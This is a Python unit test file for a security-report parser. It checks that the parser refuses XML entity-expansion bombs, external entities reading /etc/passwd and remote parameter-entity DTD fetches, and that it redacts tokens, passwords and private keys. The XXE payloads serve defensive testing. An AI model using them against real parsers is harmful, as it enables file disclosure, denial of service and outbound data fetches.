import unittest
from _isolate import ROOT
from Cores.Services import parsers
from Cores.Services.parsers import common
ROOTS={"openvas":'<report format_id="x"><report><results><result><host>%s</host></result></results></report></report>',"burp":'<issues burpVersion="1"><issue><host>%s</host></issue></issues>',"zap":'<OWASPZAPReport><site name="%s"/></OWASPZAPReport>',"nikto":'<niktoscan><scandetails targetip="%s"/></niktoscan>',"sslscan":'<document title="SSLScan Results"><ssltest host="%s"/></document>'}
ROOT_NAMES={"openvas":"report","burp":"issues","zap":"OWASPZAPReport","nikto":"niktoscan","sslscan":"document"}
class XmlSafetyTests(unittest.TestCase):
    def test_billion_laughs_refused(self):
        for fmt,body in ROOTS.items():
            text='<?xml version="1.0"?><!DOCTYPE %s [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;">]>'%ROOT_NAMES[fmt]+body%"&lol2;"
            with self.assertRaises(ValueError,msg=fmt) as caught:parsers.parse(text,fmt)
            self.assertIn("refused",str(caught.exception),fmt)
    def test_external_entity_refused(self):
        for fmt,body in ROOTS.items():
            text='<?xml version="1.0"?><!DOCTYPE %s [<!ENTITY ext SYSTEM "file:///etc/passwd">]>'%ROOT_NAMES[fmt]+body%"&ext;"
            with self.assertRaises(ValueError,msg=fmt):parsers.parse(text,fmt)
    def test_parameter_entity_refused(self):
        for fmt,body in ROOTS.items():
            text='<?xml version="1.0"?><!DOCTYPE %s [<!ENTITY %% remote SYSTEM "http://192.0.2.1/x.dtd">%%remote;]>'%ROOT_NAMES[fmt]+body%"192.0.2.1"
            with self.assertRaises(ValueError,msg=fmt):parsers.parse(text,fmt)
    def test_doctype_after_root_is_not_stripped(self):
        self.assertEqual("<a/><!DOCTYPE b>",common.strip_doctype("<a/><!DOCTYPE b>"))
        self.assertEqual('<?xml version="1.0"?><r/>',common.strip_doctype('<?xml version="1.0"?><!DOCTYPE r SYSTEM "r.dtd"><r/>'))
    def test_root_detection_ignores_markers_in_text(self):
        self.assertEqual(("issues",' burpVersion="1"'),common.xml_root('<?xml version="1.0"?><!-- c --><!DOCTYPE issues [<!ELEMENT issues (issue*)>]><issues burpVersion="1"><issue><![CDATA[<NessusClientData_v2>]]></issue></issues>'))
        self.assertEqual("burp",parsers.detect('<issues burpVersion="1"><issue><issueDetail><![CDATA[<NessusClientData_v2> <niktoscan>]]></issueDetail></issue></issues>'))
    def test_redaction(self):
        text=common.clean_text("Authorization: Bearer abc.def\npassword=hunter2 and token: zzz9\n-----BEGIN RSA PRIVATE KEY-----\nMIIB\n-----END RSA PRIVATE KEY-----")
        for secret in ("abc.def","hunter2","zzz9","MIIB"):self.assertNotIn(secret,text)
        self.assertIn("[private key removed]",text)
